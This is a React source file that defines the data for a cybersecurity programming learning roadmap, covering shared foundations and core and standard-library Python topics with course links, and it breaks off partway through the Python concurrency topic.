import { useState, useEffect, useRef, Fragment } from "react";
import { Terminal, Circle, CheckCircle2, ChevronDown, ChevronRight, ExternalLink, Flame, StickyNote, Download, Target, Gauge, Play } from "lucide-react";

const PHASES = [
 {
  "id": 1,
  "code": "FD",
  "title": "Shared foundations",
  "tagline": "The ideas every language below shares.",
  "level": "All languages",
  "why": "Every language here touches the same things: bytes, encodings, data formats and patterns. Learn them once and every language gets easier.",
  "canDo": "You can move between bytes, text and numbers, decode layered encodings, match patterns with regular expressions, read documentation quickly, and publish your work on GitHub.",
  "stop": [
   "Computer-science theory (Big-O proofs, automata, compilers)",
   "Competitive-programming tricks",
   "Any GUI toolkit"
  ],
  "gate": "your Git repository with a README, a .gitignore and dated commits, plus a page of the regex and encoding exercises you solved.",
  "subs": [
   "A · Data, text and patterns",
   "B · Working habits"
  ],
  "topics": [
   {
    "t": "Bits, bytes, number bases and endianness",
    "sub": "A · Data, text and patterns",
    "d": 1,
    "why": "Packet headers, file formats, shellcode and checksums are all bytes. Most parsing and exploit bugs are byte-handling bugs.",
    "learn": [
     [
      "Concepts",
      "bit, byte, nibble; binary, octal, decimal and hex conversion; two's complement; signed vs unsigned; integer overflow and wraparound; big-endian vs little-endian; bitwise AND, OR, XOR, NOT, shifts; masks"
     ],
     [
      "Techniques",
      "convert by hand; use XOR as a toggle; read a hex dump; check a number's bytes in memory order"
     ]
    ],
    "dep": "Done when: you can convert 0x7f000001 to 127.0.0.1 by hand, say how 0x12345678 sits in memory on a little-endian machine, and explain why 255 + 1 wraps in a single byte.",
    "r": "Harvard CS50x (free)",
    "u": "https://cs50.harvard.edu/x/",
    "more": [
     {
      "l": "Wikipedia: Endianness",
      "u": "https://en.wikipedia.org/wiki/Endianness"
     },
     {
      "l": "Wikipedia: Two's complement",
      "u": "https://en.wikipedia.org/wiki/Two%27s_complement"
     }
    ],
    "video": [
     {
      "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
      "u": "https://cs50.harvard.edu/x/",
      "n": "Lecture 4 (Memory) covers hexadecimal and how values sit in memory"
     }
    ]
   },
   {
    "t": "Text encodings — ASCII, UTF-8, UTF-16, base64, hex and URL encoding",
    "sub": "A · Data, text and patterns",
    "d": 1,
    "why": "Malware and phishing hide payloads in layers of encoding, and logs mix encodings. PowerShell's -EncodedCommand is UTF-16LE base64, which trips up everyone once.",
    "learn": [
     [
      "Concepts",
      "character vs byte; ASCII table; Unicode code points; UTF-8 variable length; UTF-16LE (Windows); base64 alphabet and padding; hex encoding; URL percent-encoding; HTML entities; XOR and ROT13 are obfuscation, not encryption"
     ],
     [
      "Tools",
      "CyberChef, xxd, base64, iconv"
     ],
     [
      "Techniques",
      "decode layered encodings (base64, then gzip, then text); spot base64 by its alphabet and trailing =; tell UTF-16LE by its NUL bytes"
     ]
    ],
    "dep": "Done when: you can decode a double-encoded string by hand and with CyberChef, and explain why a base64 string from PowerShell decodes to garbage until you treat it as UTF-16LE.",
    "r": "CyberChef (GCHQ)",
    "u": "https://gchq.github.io/CyberChef/",
    "more": [
     {
      "l": "Wikipedia: UTF-8",
      "u": "https://en.wikipedia.org/wiki/UTF-8"
     }
    ],
    "video": [
     {
      "l": "Characters, Symbols and the Unicode Miracle (Computerphile, Tom Scott)",
      "u": "https://www.youtube.com/watch?v=MijmeoH9LT4",
      "n": "Why UTF-8 exists and how it works"
     },
     {
      "l": "A Guide to Unicode (James Bennett, 21 parts, includes Unicode in Python)",
      "u": "https://classcentral.com/classroom/youtube-talk-james-bennett-a-s-guide-to-unicode-245096",
      "n": "Unicode and encodings with a Python section"
     }
    ]
   },
   {
    "t": "Data formats — JSON, CSV, XML, YAML, INI and line-based logs",
    "sub": "A · Data, text and patterns",
    "d": 1,
    "why": "SIEMs, EDRs and threat-intel APIs speak JSON, CSV and XML, and tools are configured in YAML and INI.",
    "learn": [
     [
      "Concepts",
      "syntax and nesting of each format; escaping and quoting; NDJSON (one JSON object per line); syslog lines; Windows event XML; schema vs free text"
     ],
     [
      "Tools",
      "jq, a text editor with syntax checking"
     ],
     [
      "Techniques",
      "read each format by eye; convert CSV to JSON and back; pull one nested field out of JSON; recognize malformed input"
     ]
    ],
    "dep": "Done when: you can turn a CSV of IP addresses into JSON and back, extract one nested field from a JSON document, and say what is wrong with a broken YAML file.",
    "r": "JSON.org",
    "u": "https://www.json.org/",
    "more": [
     {
      "l": "jq manual",
      "u": "https://jqlang.github.io/jq/manual/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "The Data Wrangling lecture shows how to pull fields out of structured text"
     }
    ]
   },
   {
    "t": "Regular expressions — one syntax used everywhere",
    "sub": "A · Data, text and patterns",
    "d": 2,
    "why": "Detection rules, log parsing and hunting queries are regular expressions, in every language you will use.",
    "learn": [
     [
      "Concepts",
      "literals; character classes ([a-z], \\d, \\w, \\s); anchors (^, $, \\b); quantifiers (*, +, ?, {n,m}); greedy vs lazy; groups and capture; alternation; non-capturing groups; backreferences; lookahead and lookbehind basics; flags (i, m, s, x); flavor differences (POSIX in grep -E, PCRE, Python re, Rust regex, .NET in PowerShell)"
     ],
     [
      "Techniques",
      "extract IPv4 addresses, timestamps, emails, URLs and MD5/SHA-256 hashes; test on sample logs; avoid catastrophic backtracking (ReDoS)"
     ]
    ],
    "dep": "Done when: you can write one pattern each for IPv4 addresses, ISO timestamps and SHA-256 hashes, say where each over-matches, and explain what makes a pattern vulnerable to ReDoS.",
    "r": "RegexOne (interactive lessons)",
    "u": "https://regexone.com/",
    "more": [
     {
      "l": "regex101",
      "u": "https://regex101.com/"
     },
     {
      "l": "Regular-Expressions.info",
      "u": "https://www.regular-expressions.info/"
     }
    ],
    "video": [
     {
      "l": "Complete Regular Expressions Tutorial with exercises (Keith Galli, YouTube, 18 parts)",
      "u": "https://classcentral.com/classroom/youtube-complete-regular-expressions-tutorial-with-exercises-for-practice-162008",
      "n": "Start here: it has practice exercises"
     },
     {
      "l": "Learn Regular Expressions (Regex), crash course (freeCodeCamp, YouTube, 31 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-learn-regular-expressions-regex-crash-course-for-beginners-105046",
      "n": "A longer crash course"
     },
     {
      "l": "Regex Tutorial: Regular Expressions Explained (Dave Gray, 23 minutes)",
      "u": "https://classcentral.com/course/youtube-regex-tutorial-regular-expressions-explained-132791",
      "n": "A 23-minute first pass"
     }
    ]
   },
   {
    "t": "Reading documentation and debugging",
    "sub": "B · Working habits",
    "d": 1,
    "why": "You will constantly use unfamiliar tools and libraries. Speed comes from reading docs and errors, not from memorizing.",
    "learn": [
     [
      "Concepts",
      "man page sections (1 commands, 2 syscalls, 3 library, 5 file formats, 8 admin); --help; reading a stack trace from the bottom up; minimal reproducible example"
     ],
     [
      "Commands",
      "man, man -k, --help, type, apropos"
     ],
     [
      "Techniques",
      "read the official docs first; reduce a failing case to its smallest form; print and log intermediate values; read a library's source on GitHub"
     ]
    ],
    "dep": "Done when: you can find the exact arguments of an unfamiliar function in the official docs of each language you use, and shrink a failing script to a ten-line reproduction.",
    "r": "Linux man pages (man7.org)",
    "u": "https://man7.org/linux/man-pages/",
    "more": [
     {
      "l": "Python documentation",
      "u": "https://docs.python.org/3/"
     },
     {
      "l": "cppreference",
      "u": "https://en.cppreference.com/"
     },
     {
      "l": "Microsoft Learn: PowerShell",
      "u": "https://learn.microsoft.com/en-us/powershell/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "The Debugging and Profiling lecture"
     }
    ]
   },
   {
    "t": "Git and GitHub for your proof",
    "sub": "B · Working habits",
    "d": 1,
    "why": "Every phase gate asks for a public link, steady commit history shows real work, and a leaked secret in a repository is a real incident.",
    "learn": [
     [
      "Commands",
      "git init, clone, status, add, commit, log, diff, branch, switch, merge, push, pull, restore, revert, blame"
     ],
     [
      "Concepts",
      "repository, commit, branch, remote, merge conflict, .gitignore, tags, README, secrets rotation after a leak"
     ],
     [
      "Techniques",
      "small dated commits; never commit keys, tokens or samples of live malware; write a README that says what the tool does and how to run it"
     ]
    ],
    "dep": "Done when: your repository has a README, a .gitignore and several dated commits, you can undo a bad commit, and you know what to do if a secret is pushed.",
    "r": "Pro Git (free book)",
    "u": "https://git-scm.com/book",
    "more": [
     {
      "l": "GitHub Docs",
      "u": "https://docs.github.com/"
     },
     {
      "l": "Gitleaks (GitHub)",
      "u": "https://github.com/gitleaks/gitleaks"
     }
    ],
    "video": [
     {
      "l": "Git and GitHub (freeCodeCamp, YouTube, 11 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-git-github-56997",
      "n": "Branching, cloning, commits, merging, merge conflicts, rebasing, undoing commits"
     },
     {
      "l": "Git and GitHub Crash Course for Beginners (freeCodeCamp)",
      "u": "https://www.freecodecamp.org/news/git-and-github-crash-course-for-beginners/",
      "n": "A short guided course"
     },
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "The Version Control (Git) lecture explains how Git works underneath"
     }
    ]
   }
  ],
  "guide": "Do this alongside Python. Watch the Unicode video and one regex course, practice regex on RegexOne until it feels easy, and set up Git before your first project. MIT's Missing Semester gives you the Git and debugging lectures.",
  "courses": [
   {
    "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
    "u": "https://cs50.harvard.edu/x/",
    "n": "C lectures: 1 C, 2 Arrays, 3 Algorithms, 4 Memory, 5 Data Structures"
   },
   {
    "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
    "u": "https://missing.csail.mit.edu/2020",
    "n": "2020 lectures: The Shell, Shell Tools and Scripting, Editors (Vim), Data Wrangling, Command-line Environment, Version Control (Git), Debugging and Profiling, Metaprogramming, Security and Cryptography"
   },
   {
    "l": "Complete Regular Expressions Tutorial with exercises (Keith Galli, YouTube, 18 parts)",
    "u": "https://classcentral.com/classroom/youtube-complete-regular-expressions-tutorial-with-exercises-for-practice-162008",
    "n": "Syntax, quantifiers, character classes, groups, lookahead and lookbehind, practice exercises"
   },
   {
    "l": "Characters, Symbols and the Unicode Miracle (Computerphile, Tom Scott)",
    "u": "https://www.youtube.com/watch?v=MijmeoH9LT4",
    "n": "Why UTF-8 exists and how it works"
   },
   {
    "l": "Git and GitHub (freeCodeCamp, YouTube, 11 parts)",
    "u": "https://classcentral.com/classroom/freecodecamp-git-github-56997",
    "n": "Branching, cloning, commits, merging, merge conflicts, rebasing, undoing commits"
   }
  ]
 },
 {
  "id": 2,
  "code": "PY",
  "title": "Python",
  "tagline": "The main language of security automation.",
  "level": "Level 3 · Build",
  "why": "Python is the main language of security automation: log parsing, enrichment, scanning, packet work, CTF exploits, malware triage and SOAR glue.",
  "canDo": "Write, test and ship command-line tools of a few hundred lines; parse logs and binary data; talk to APIs and sockets; and read any Python security script or library.",
  "stop": [
   "Web frameworks (Django, Flask) beyond reading a small app",
   "Machine-learning libraries unless a project needs them",
   "Metaclasses, descriptors and C extensions",
   "GUI toolkits",
   "Async frameworks beyond the basics of asyncio"
  ],
  "gate": "the repositories of your five Python projects (log analyzer, port scanner, IOC enrichment, PCAP summarizer, file triage).",
  "subs": [
   "A · Core language",
   "B · Standard library for security work",
   "C · Third-party libraries",
   "D · Secure Python",
   "E · Proof projects"
  ],
  "topics": [
   {
    "t": "Types, data structures and strings",
    "sub": "A · Core language",
    "d": 1,
    "why": "Logs, IOCs and packet fields are strings, bytes and dictionaries. Confusing bytes with text causes most parsing bugs.",
    "learn": [
     [
      "Concepts",
      "dynamic typing; mutable vs immutable; truthiness; None; identity (is) vs equality (==); slicing and negative indexes; unpacking; copy vs deepcopy; str vs bytes"
     ],
     [
      "Classes and types",
      "int, float, bool, str, bytes, bytearray, list, tuple, dict, set, frozenset, NoneType"
     ],
     [
      "Methods",
      "str.split, rsplit, partition, strip, replace, startswith, endswith, find, join, format, encode; bytes.decode, hex, fromhex; list.append, extend, pop, sort, index; dict.get, items, keys, values, setdefault, update, pop; set.add, union, intersection, difference"
     ],
     [
      "Functions",
      "len, range, enumerate, zip, sorted, reversed, sum, min, max, any, all, map, filter, isinstance, type, repr, hex, ord, chr, int(x, base)"
     ],
     [
      "Syntax",
      "f-strings; list, dict and set comprehensions; generator expressions; conditional expressions; unpacking with *"
     ],
     [
      "Techniques",
      "dedupe and normalize IOCs with sets; count with dicts; build lookup tables"
     ]
    ],
    "dep": "Done when: you can read a file of mixed IPs and domains, split them into two sets, dedupe and sort them, and convert a hex string to bytes and back, with no tutorial open.",
    "r": "The Python Tutorial",
    "u": "https://docs.python.org/3/tutorial/",
    "more": [
     {
      "l": "Automate the Boring Stuff with Python",
      "u": "https://automatetheboringstuff.com/"
     },
     {
      "l": "Python built-in types",
      "u": "https://docs.python.org/3/library/stdtypes.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 0 (variables, strings) and Lecture 2 (lists, dictionaries)"
     },
     {
      "l": "Python for Everybody (Dr. Chuck, free)",
      "u": "https://www.py4e.com/",
      "n": "Strings, lists, dictionaries and tuples"
     },
     {
      "l": "CS50P Shorts: short topic videos (API calls, capture groups, classes, modules and packages, debugging, dictionaries)",
      "u": "https://cs50.harvard.edu/python/shorts/",
      "n": "The Dictionaries short"
     }
    ]
   },
   {
    "t": "Control flow, functions and generators",
    "sub": "A · Core language",
    "d": 1,
    "why": "Evidence files are huge. Streaming them with generators keeps tools from crashing and keeps memory flat.",
    "learn": [
     [
      "Syntax",
      "if/elif/else; for and while (with break, continue, else); def; default and keyword arguments; *args and **kwargs; return; lambda; nested functions; global and nonlocal; yield; decorators (read only); type hints; match (read only)"
     ],
     [
      "Concepts",
      "scope (local, enclosing, global, built-in); iterators and the iterator protocol; lazy evaluation; first-class functions; recursion limit"
     ],
     [
      "Functions",
      "iter, next, sorted(key=), functools.partial, functools.lru_cache, itertools.islice, itertools.chain, itertools.groupby"
     ],
     [
      "Techniques",
      "stream a multi-gigabyte log with a generator instead of readlines(); write a parser as small functions; cache lookups"
     ]
    ],
    "dep": "Done when: you can process a 1 GB file line by line with a generator in constant memory and yield only the matching lines.",
    "r": "Python tutorial: control flow",
    "u": "https://docs.python.org/3/tutorial/controlflow.html",
    "more": [
     {
      "l": "itertools",
      "u": "https://docs.python.org/3/library/itertools.html"
     },
     {
      "l": "functools",
      "u": "https://docs.python.org/3/library/functools.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lectures 1 and 2, then Lecture 9 (generators, comprehensions, *args and **kwargs)"
     }
    ]
   },
   {
    "t": "Files, paths and the filesystem",
    "sub": "A · Core language",
    "d": 1,
    "why": "Triage, file-integrity monitoring and evidence collection all walk and read files, and timestamps and symlinks matter in forensics.",
    "learn": [
     [
      "Functions",
      "open, os.walk, os.scandir, os.stat, os.chmod, os.path.join, os.path.realpath, os.path.commonpath, os.path.getsize, shutil.copy2, shutil.copytree, shutil.move, shutil.rmtree, glob.glob, tempfile.mkstemp, tempfile.TemporaryDirectory"
     ],
     [
      "Classes and types",
      "pathlib.Path, io.BytesIO, io.StringIO"
     ],
     [
      "Methods",
      "Path.iterdir, rglob, read_text, read_bytes, write_text, stat, resolve, exists, is_file, is_symlink, suffix, name, parent; file.read, readline, write, seek, tell, close"
     ],
     [
      "Concepts",
      "text vs binary mode; encoding='utf-8' with errors='replace' or 'surrogateescape'; context managers (with); mtime, atime and ctime; symlinks; path traversal"
     ],
     [
      "Techniques",
      "walk a tree without following symlinks; read in fixed-size chunks; handle undecodable bytes; hash every file"
     ]
    ],
    "dep": "Done when: you can walk a directory, skip symlinks, and write a CSV of path, size, mtime and SHA-256 for every file without loading any file fully into memory.",
    "r": "pathlib",
    "u": "https://docs.python.org/3/library/pathlib.html",
    "more": [
     {
      "l": "os module",
      "u": "https://docs.python.org/3/library/os.html"
     },
     {
      "l": "shutil",
      "u": "https://docs.python.org/3/library/shutil.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 6: File I/O"
     }
    ]
   },
   {
    "t": "Errors, exceptions and logging",
    "sub": "A · Core language",
    "d": 2,
    "why": "A tool that swallows errors silently produces wrong evidence, and logs are your audit trail.",
    "learn": [
     [
      "Syntax",
      "try, except, else, finally; raise; raise from; with; custom exception classes; assert"
     ],
     [
      "Classes and types",
      "Exception, OSError, FileNotFoundError, PermissionError, ValueError, KeyError, UnicodeDecodeError, TimeoutError, ConnectionError"
     ],
     [
      "Libraries",
      "logging (getLogger, setLevel, basicConfig, FileHandler, StreamHandler, Formatter, levels DEBUG to CRITICAL), traceback, warnings"
     ],
     [
      "Concepts",
      "fail loudly rather than silently; never use a bare except; assert is removed with -O so never use it for security checks; context managers (__enter__, __exit__)"
     ]
    ],
    "dep": "Done when: your script logs to a file and the console at different levels, continues past one unreadable file, and reports exactly which files failed and why.",
    "r": "logging",
    "u": "https://docs.python.org/3/library/logging.html",
    "more": [
     {
      "l": "Logging HOWTO",
      "u": "https://docs.python.org/3/howto/logging.html"
     },
     {
      "l": "Errors and exceptions",
      "u": "https://docs.python.org/3/tutorial/errors.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 3: Exceptions"
     }
    ]
   },
   {
    "t": "Modules, virtual environments and dependencies",
    "sub": "A · Core language",
    "d": 1,
    "why": "Supply-chain attacks hit Python packages, and reproducible environments keep your tools from breaking.",
    "learn": [
     [
      "Syntax",
      "import, from ... import, as; if __name__ == \"__main__\"; __init__.py; relative imports"
     ],
     [
      "Commands",
      "python -m venv, pip install, pip freeze, pip list, pip show, pip install -r requirements.txt, python -m pip, pipx"
     ],
     [
      "Concepts",
      "standard library vs third-party; site-packages; sys.path; pyproject.toml; pinned requirements; typosquatting and dependency confusion; never run untrusted code on your host"
     ],
     [
      "Tools",
      "pip-audit"
     ],
     [
      "Techniques",
      "one virtual environment per project; pin versions; audit dependencies before shipping"
     ]
    ],
    "dep": "Done when: your project has its own virtual environment, a pinned requirements.txt and a clean pip-audit run.",
    "r": "Python Packaging User Guide",
    "u": "https://packaging.python.org/",
    "more": [
     {
      "l": "venv",
      "u": "https://docs.python.org/3/library/venv.html"
     },
     {
      "l": "pip-audit (GitHub)",
      "u": "https://github.com/pypa/pip-audit"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 4 covers using and making modules and packages. Virtual environments are not covered, so read the venv docs"
     }
    ]
   },
   {
    "t": "Classes and objects — enough to read libraries",
    "sub": "A · Core language",
    "d": 2,
    "why": "Scapy packets, requests sessions and YARA rules are objects. You must read them, and dataclasses keep your own tool's data tidy.",
    "learn": [
     [
      "Syntax",
      "class; __init__; self; instance vs class attributes; @property; @staticmethod; @classmethod; inheritance and super(); __repr__, __str__, __eq__, __hash__; __enter__, __exit__; __iter__, __next__; __getitem__"
     ],
     [
      "Classes and types",
      "dataclasses.dataclass (field, asdict), enum.Enum, typing (Optional, TypedDict), collections.namedtuple"
     ],
     [
      "Functions",
      "help, dir, vars, isinstance, getattr, hasattr, inspect.signature"
     ],
     [
      "Concepts",
      "composition over inheritance; duck typing; encapsulation by convention"
     ],
     [
      "Techniques",
      "model an IOC, a finding or a log event as a dataclass; learn an unfamiliar class by its methods and docstrings"
     ]
    ],
    "dep": "Done when: you can model a log event as a dataclass with parsing and serialization methods, and read Scapy's Packet class docs well enough to explain how layers stack.",
    "r": "Python tutorial: classes",
    "u": "https://docs.python.org/3/tutorial/classes.html",
    "more": [
     {
      "l": "dataclasses",
      "u": "https://docs.python.org/3/library/dataclasses.html"
     },
     {
      "l": "enum",
      "u": "https://docs.python.org/3/library/enum.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 8: Object-Oriented Programming"
     },
     {
      "l": "CS50P Shorts: short topic videos (API calls, capture groups, classes, modules and packages, debugging, dictionaries)",
      "u": "https://cs50.harvard.edu/python/shorts/",
      "n": "The Classes short"
     }
    ]
   },
   {
    "t": "Command-line tools — arguments, input, output and exit codes",
    "sub": "A · Core language",
    "d": 1,
    "why": "SOC and IR tools run inside pipelines and cron jobs, and arguments and exit codes are how they chain.",
    "learn": [
     [
      "Libraries",
      "argparse (ArgumentParser, add_argument, type, choices, required, default, action='store_true', nargs, subparsers, mutually exclusive groups); sys (argv, stdin, stdout, stderr, exit); getpass; os.environ; shlex (split, quote); signal"
     ],
     [
      "Concepts",
      "stdin, stdout and stderr; exit codes (0 success, non-zero failure); reading from pipes; output formats (human, JSON, CSV); never pass secrets as arguments because ps shows them"
     ],
     [
      "Techniques",
      "read stdin or a file; write machine-readable output to stdout and logs to stderr; return a meaningful exit code; add --help; use a shebang and chmod +x"
     ]
    ],
    "dep": "Done when: your tool works in `cat logs | tool --format json | jq` and returns exit code 1 when it finds a match.",
    "r": "argparse",
    "u": "https://docs.python.org/3/library/argparse.html",
    "more": [
     {
      "l": "sys",
      "u": "https://docs.python.org/3/library/sys.html"
     },
     {
      "l": "shlex",
      "u": "https://docs.python.org/3/library/shlex.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 4 covers sys.argv and Lecture 9 covers argparse"
     }
    ]
   },
   {
    "t": "Text, patterns and structured data",
    "sub": "B · Standard library for security work",
    "d": 2,
    "why": "Everything you ingest is text in some format, and extraction and decoding are the daily work.",
    "learn": [
     [
      "Libraries",
      "re (compile, search, match, fullmatch, findall, finditer, sub, split, flags re.I, re.M, re.S, re.X, groups, named groups (?P<name>), re.escape); json (load, loads, dump, dumps, indent, default=); csv (reader, DictReader, writer, DictWriter); xml.etree.ElementTree (parse, findall, iter, attrib, text); configparser; urllib.parse (urlparse, parse_qs, quote, unquote, urljoin); base64 (b64encode, b64decode, urlsafe_b64decode); binascii (hexlify, unhexlify, crc32); html (escape, unescape); gzip; zipfile; tarfile"
     ],
     [
      "Techniques",
      "extract fields with named groups; normalize timestamps; parse JSON lines; flatten nested JSON; decode layered encodings (base64 then gzip); extract archives safely by checking each member path first"
     ]
    ],
    "dep": "Done when: you can parse an auth log, an NDJSON file and a CSV with one function each, and decode a base64-then-gzip blob in code.",
    "r": "re",
    "u": "https://docs.python.org/3/library/re.html",
    "more": [
     {
      "l": "json",
      "u": "https://docs.python.org/3/library/json.html"
     },
     {
      "l": "csv",
      "u": "https://docs.python.org/3/library/csv.html"
     },
     {
      "l": "base64",
      "u": "https://docs.python.org/3/library/base64.html"
     },
     {
      "l": "zipfile",
      "u": "https://docs.python.org/3/library/zipfile.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 7: Regular Expressions, and Lecture 4 for JSON"
     },
     {
      "l": "Complete Regular Expressions Tutorial with exercises (Keith Galli, YouTube, 18 parts)",
      "u": "https://classcentral.com/classroom/youtube-complete-regular-expressions-tutorial-with-exercises-for-practice-162008",
      "n": "Regex practice"
     }
    ]
   },
   {
    "t": "Bytes and binary data",
    "sub": "B · Standard library for security work",
    "d": 3,
    "why": "File formats, packets and shellcode are binary, and struct and bytes are how you read and write them safely.",
    "learn": [
     [
      "Libraries",
      "struct (pack, unpack, unpack_from, calcsize; format characters < > ! = B H I Q s x); ctypes (Structure, c_uint32, POINTER; basics); mmap; io.BytesIO; zlib.crc32; binascii"
     ],
     [
      "Classes and types",
      "bytes, bytearray, memoryview"
     ],
     [
      "Methods",
      "int.from_bytes, int.to_bytes, bytes.hex, bytes.fromhex, bytearray slicing"
     ],
     [
      "Concepts",
      "endianness; alignment; magic numbers; length-prefixed fields; never trust a length field (bounds checking); signed vs unsigned; entropy"
     ],
     [
      "Techniques",
      "parse a fixed header (PNG chunk, ELF header, IP header) with struct and bounds checks; XOR-decode a buffer with a repeating key; search a binary for magic bytes; compute the entropy of a file"
     ]
    ],
    "dep": "Done when: you can parse the first 64 bytes of an ELF or PE file into named fields with struct, verify its magic number, and compute the entropy of each section.",
    "r": "struct",
    "u": "https://docs.python.org/3/library/struct.html",
    "more": [
     {
      "l": "ctypes",
      "u": "https://docs.python.org/3/library/ctypes.html"
     },
     {
      "l": "Built-in types: bytes and bytearray",
      "u": "https://docs.python.org/3/library/stdtypes.html#bytes-objects"
     }
    ],
    "video": [
     {
      "l": "PE File Format Basics for Malware Analysis and Reverse Engineering (Dr Josh Stroschein)",
      "u": "https://classcentral.com/classroom/youtube-mm-08-pe-file-format-basics-for-malware-analysis-and-reverse-engineering-306606",
      "n": "Shows the PE header layout that you will later parse with struct"
     }
    ]
   },
   {
    "t": "Processes, the operating system and time",
    "sub": "B · Standard library for security work",
    "d": 2,
    "why": "IR timelines fail on time zones, and calling tools safely avoids command injection inside your own scripts.",
    "learn": [
     [
      "Libraries",
      "os (environ, getcwd, listdir, getpid, getuid, urandom); subprocess (run, Popen, PIPE, STDOUT, DEVNULL, check, capture_output, text, timeout, communicate); platform; sys.platform; signal; shutil.which; datetime (datetime, date, timedelta, timezone, fromtimestamp, strptime, strftime, isoformat); time (time, sleep, monotonic); zoneinfo"
     ],
     [
      "Concepts",
      "timezone-aware vs naive datetimes; Unix epoch; Windows FILETIME (100 ns ticks since 1601); always UTC internally; pass arguments as a list and use shell=False; never build a shell string from untrusted data; always set a timeout"
     ],
     [
      "Techniques",
      "run an external tool and capture its output safely; convert epoch and FILETIME to UTC; normalize every timestamp to ISO-8601 UTC"
     ]
    ],
    "dep": "Done when: you can merge events from two logs in different time zones into one sorted UTC timeline, and run nmap or dig from Python without shell=True.",
    "r": "subprocess",
    "u": "https://docs.python.org/3/library/subprocess.html",
    "more": [
     {
      "l": "datetime",
      "u": "https://docs.python.org/3/library/datetime.html"
     },
     {
      "l": "zoneinfo",
      "u": "https://docs.python.org/3/library/zoneinfo.html"
     }
    ],
    "video": []
   },
   {
    "t": "Networking — sockets, IP addresses and TLS",
    "sub": "B · Standard library for security work",
    "d": 3,
    "why": "Scanners, banner grabbers, honeypots and C2 detection start from sockets, and ipaddress and ssl cover the rest.",
    "learn": [
     [
      "Libraries",
      "socket (socket, AF_INET, AF_INET6, SOCK_STREAM, SOCK_DGRAM, connect, connect_ex, bind, listen, accept, send, sendall, recv, recvfrom, sendto, settimeout, setsockopt, SO_REUSEADDR, getaddrinfo, gethostbyname, shutdown, close); ipaddress (ip_address, ip_network, ip_interface, hosts, subnets, is_private, is_global, overlaps); ssl (create_default_context, wrap_socket, getpeercert, check_hostname, verify_mode); selectors; socketserver (read); http.client; http.server (read)"
     ],
     [
      "Concepts",
      "TCP handshake outcomes (refused vs timeout vs success); blocking vs non-blocking; timeouts; partial reads and writes; scanning only systems you own or are authorized to test"
     ],
     [
      "Techniques",
      "TCP connect scan; banner grab with a timeout; UDP probe; TCP echo server and client; expand a CIDR block into hosts; read a certificate's subject and expiry"
     ]
    ],
    "dep": "Done when: you can scan a /28 on your own lab network for 20 common ports with timeouts, grab banners, and print the TLS certificate subject and expiry of one host.",
    "r": "socket",
    "u": "https://docs.python.org/3/library/socket.html",
    "more": [
     {
      "l": "Socket Programming HOWTO",
      "u": "https://docs.python.org/3/howto/sockets.html"
     },
     {
      "l": "ipaddress",
      "u": "https://docs.python.org/3/library/ipaddress.html"
     },
     {
      "l": "ssl",
      "u": "https://docs.python.org/3/library/ssl.html"
     }
    ],
    "video": [
     {
      "l": "Python 102: building a port scanner (The Cyber Mentor, YouTube)",
      "u": "https://classcentral.com/course/youtube-zero-to-hero-pentesting-episode-3-python-102-building-a-terrible-port-scanner-and-a-giveaway-179942",
      "n": "Sockets and a simple scanner in one video"
     },
     {
      "l": "Network programming with Python (freeCodeCamp, YouTube)",
      "u": "https://classcentral.com/classroom/freecodecamp-network-programming-with-python-course-build-a-port-scanner-mailing-client-chat-room-ddos-104993",
      "n": "Network programming with Python"
     },
     {
      "l": "Python 3 for penetration testing (YouTube, via Class Central)",
      "u": "https://classcentral.com/course/youtube-python3-for-penetration-testing-80220",
      "n": "TCP client and server, banner grabbing"
     }
    ]
   },
   {
    "t": "Concurrency — threads, processes and asyncio",
    "sub": "B · Standard library for security work",
    "d": 3,
    "why": "Scanning and enrichment are I/O-bound, so concurrency makes them usable, and unbounded concurrency makes you the attacker or gets you banned.",
    "learn": [
     [
      "Libraries",
      "threading (Thread, Lock, Event); queue.Queue; concurrent.futures (ThreadPoolExecutor, ProcessPoolExecutor, submit, map, as_completed); multiprocessing.Pool; asyncio (run, gather, create_task, Semaphore, open_connection, wait_for, to_thread, async with)"
     ],
     [
      "Concepts",
      "I/O-bound vs CPU-bound; the GIL; race conditions and locks; rate limiting; back-off; cancellation; bounded concurrency"
     ],
     [
      "Techniques",
      "threaded port scan with a worker pool; async enrichment of 1,000 IPs with a semaphore and timeouts; progress reporting; polite rate limits for APIs"
     ]
    ],
    "dep": "Done when: your scanner or enrichment tool has a configurable concurrency limit and timeouts, and you can explain why it beats a loop and what stops it from flooding a target.",
    "r": "asyncio",
    "u": "https://docs.python.org/3/library/asyncio.html",
    "more": [
     {
      "l": "concurrent.futures",
